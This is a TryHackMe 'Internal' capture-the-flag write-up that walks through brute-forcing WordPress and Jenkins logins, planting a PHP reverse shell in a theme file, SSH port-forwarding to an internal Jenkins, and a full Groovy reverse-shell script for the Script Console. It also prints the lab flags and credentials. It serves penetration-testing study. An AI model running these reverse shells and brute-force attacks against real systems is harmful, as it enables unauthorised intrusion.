---
tags:
  - CTF
  - TryHackMe
  - writeup
  - 123
  - docker
  - hydra
  - linux
  - phpmyadmin
  - privesc
  - ssh-tunneling
  - wordpress
  - web
  - pivoting
  - docker-privesc
difficulty: Hard
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{int3rna1_fl4g_1}
---

# Internal — TryHackMe

## Summary
A simulated black-box penetration test against an internal host. WordPress site, a hidden PHPMyAdmin instance, SSH tunneling to reach internal services, and Docker-based privilege escalation to root.

---

## Flags

| Flag | Value |
|---|---|
| user.txt | `THM{int3rna1_fl4g_1}` |
| root.txt | `THM{d0ck3r_d3str0y3r}` |

---

## Enumeration
```bash
# Add to /etc/hosts first
echo "<IP> internal.thm" >> /etc/hosts

nmap -sC -sV -T4 internal.thm
# Ports: 22 (SSH), 80 (HTTP — Apache/WordPress)

gobuster dir -u http://internal.thm -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
# /wordpress
# /blog
# /phpmyadmin  <-- key find
# /javascript
```

---

## WordPress Enumeration + Brute-Force

```bash
# Enumerate users
wpscan --url http://internal.thm/blog -e u
# Username: admin

# Brute-force password
wpscan --url http://internal.thm/blog \
  --usernames admin \
  --passwords /usr/share/wordlists/rockyou.txt
# Password: my2boys
```

---

## WordPress Shell → Initial Foothold

Log in to `/blog/wp-admin` as `admin:my2boys`.

Appearance → Theme Editor → 404.php → replace with pentestmonkey php-reverse-shell.

```bash
nc -lvnp 4444

# Trigger shell
curl http://internal.thm/blog/wp-content/themes/twentyseventeen/404.php
# Shell as www-data
```

---

## Lateral Movement to aubreanna

```bash
# Enumerate the filesystem as www-data
find / -name "*.txt" 2>/dev/null | grep -v proc

# Credentials in a temp file
cat /opt/wp-save.txt
# aubreanna:bubb13guM!@#123

su aubreanna
# or SSH in directly

cat /home/aubreanna/user.txt
# THM{int3rna1_fl4g_1}
```

Also in aubreanna's home directory:

```bash
cat /home/aubreanna/jenkins.txt
# Internal Jenkins service is running on 172.17.0.2:8080
```

> [!tip] Always Enumerate /opt and /tmp After Getting a Shell
> Developers and admins drop credential files in these locations constantly. Both lateral movement steps in this box relied on plaintext credentials in `/opt/`.

---

## SSH Tunnel to Jenkins

Jenkins is running inside Docker on an internal-only address. Forward it to your local machine via SSH tunnel.

```bash
ssh -L 8080:172.17.0.2:8080 aubreanna@internal.thm
# Now access Jenkins at http://127.0.0.1:8080
```

---

## Jenkins Brute-Force → Script Console RCE

```bash
# Brute-force Jenkins admin login
hydra -l admin -P /usr/share/wordlists/rockyou.txt \
  127.0.0.1 -s 8080 http-post-form \
  "/j_acegi_security_check:j_username=^USER^&j_password=^PASS^&from=%2F&Submit=Sign+in:Invalid username"
# Password: spongebob
```

> [!warning] Jenkins Admin = Full RCE
> Any Jenkins admin can execute arbitrary Groovy code via Script Console. This is RCE by design, not a bug. On a pentest, Jenkins admin access is always a critical finding.

Log in → Manage Jenkins → Script Console → Groovy reverse shell:

```groovy
String host = "<YOUR_IP>";
int port = 5555;
String cmd = "/bin/bash";
Process p = new ProcessBuilder(cmd).redirectErrorStream(true).start();
Socket s = new Socket(host, port);
InputStream pi = p.getInputStream(), pe = p.getErrorStream(), si = s.getInputStream();
OutputStream po = p.getOutputStream(), so = s.getOutputStream();
while (!s.isClosed()) {
  while (pi.available() > 0) so.write(pi.read());
  while (pe.available() > 0) so.write(pe.read());
  while (si.available() > 0) po.write(si.read());
  so.flush(); po.flush();
  Thread.sleep(50);
  try { p.exitValue(); break; } catch (Exception e) {}
}
p.destroy(); s.close();
```

```bash
nc -lvnp 5555
# Shell as jenkins user inside Docker container
```

---

## Docker Container → Root on Host

```bash
# Inside the Jenkins container
find / -name "*.txt" 2>/dev/null

cat /opt/note.txt
# Credentials: root:tr0ub13guM!@#123

# Exit container, SSH to host as root
ssh root@internal.thm
# Password: tr0ub13guM!@#123

cat /root/root.txt
# THM{d0ck3r_d3str0y3r}
```

---

## Attack Chain Summary

```
WordPress wpscan → admin:my2boys
  → Theme Editor PHP shell → www-data
  → /opt/wp-save.txt → aubreanna:bubb13guM!@#123 → user.txt
  → jenkins.txt → Docker internal Jenkins at 172.17.0.2:8080
  → SSH tunnel 8080 → Hydra Jenkins (admin:spongebob)
  → Script Console Groovy shell → jenkins in container
  → /opt/note.txt → root:tr0ub13guM!@#123
  → SSH root@internal.thm → root.txt
```

---

## Key Concepts

**SSH local port forwarding**
`ssh -L <local_port>:<remote_host>:<remote_port> user@host` forwards traffic from your local port through the SSH tunnel to an internal address the remote host can reach. Standard technique for pivoting to Docker-internal services.

**Jenkins Script Console**
Any Jenkins admin can execute arbitrary Groovy code via Manage Jenkins → Script Console. This is RCE by design — it's a feature, not a bug. On a pentest, Jenkins admin = full shell.

**Credentials in flat files**
Both lateral movement steps relied on plaintext credentials in `/opt/` — `wp-save.txt` and `note.txt`. Post-shell enumeration of `/opt`, `/tmp`, `/var/backups`, and web app directories almost always pays off.

> [!note] Container Does Not Equal Isolation
> The privesc here was not a container escape exploit — it was credentials inside the container that worked on the host. Credential reuse across containers and hosts is extremely common.

**Docker container escape (credential-based)**
The privesc here wasn't a container escape exploit — it was credentials left inside the container that worked on the host. Worth distinguishing from true container escapes (runc CVEs, mounted Docker socket, privileged container abuse).

---

## Tools

| Tool | Purpose |
|---|---|
| `wpscan` | WordPress user enumeration + password brute-force |
| `gobuster` | Web directory enumeration |
| `hydra` | Jenkins login brute-force |
| `ssh -L` | Local port forwarding to reach internal Jenkins |
| `nc` | Reverse shell listener |
| Jenkins Script Console | Groovy RCE |

---

## Lessons Learned

1. **Always enumerate `/opt` and `/tmp` after getting a shell.** Developers and admins drop credential files in these locations constantly. It's one of the highest-yield post-exploitation steps on CTF boxes and in real engagements.

2. **SSH tunneling is a core skill, not an advanced one.** Anytime you see an internal service (Docker network, localhost-only port, internal VLAN), local port forwarding is the first tool to reach for.

3. **Jenkins admin access is a pentest critical finding.** Script Console gives you OS-level RCE. If Jenkins is internet-facing or accessible from a compromised network segment, it needs to be flagged regardless of what other vulnerabilities exist.

4. **Container ≠ isolation.** Credentials inside a container often reuse host credentials. Even without a true escape, a compromised container frequently leads to host compromise via credential reuse or mounted volumes.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning / service enumeration |
| `gobuster` | Directory brute-forcing |
| `wpscan` | WordPress enumeration |
| `hydra` | Brute-force authentication |
| `netcat` | Reverse shell listener / networking |
| `curl` | HTTP requests / API interaction |
| `ssh` | Remote shell access |

---

*TryHackMe — Internal | Pwned*
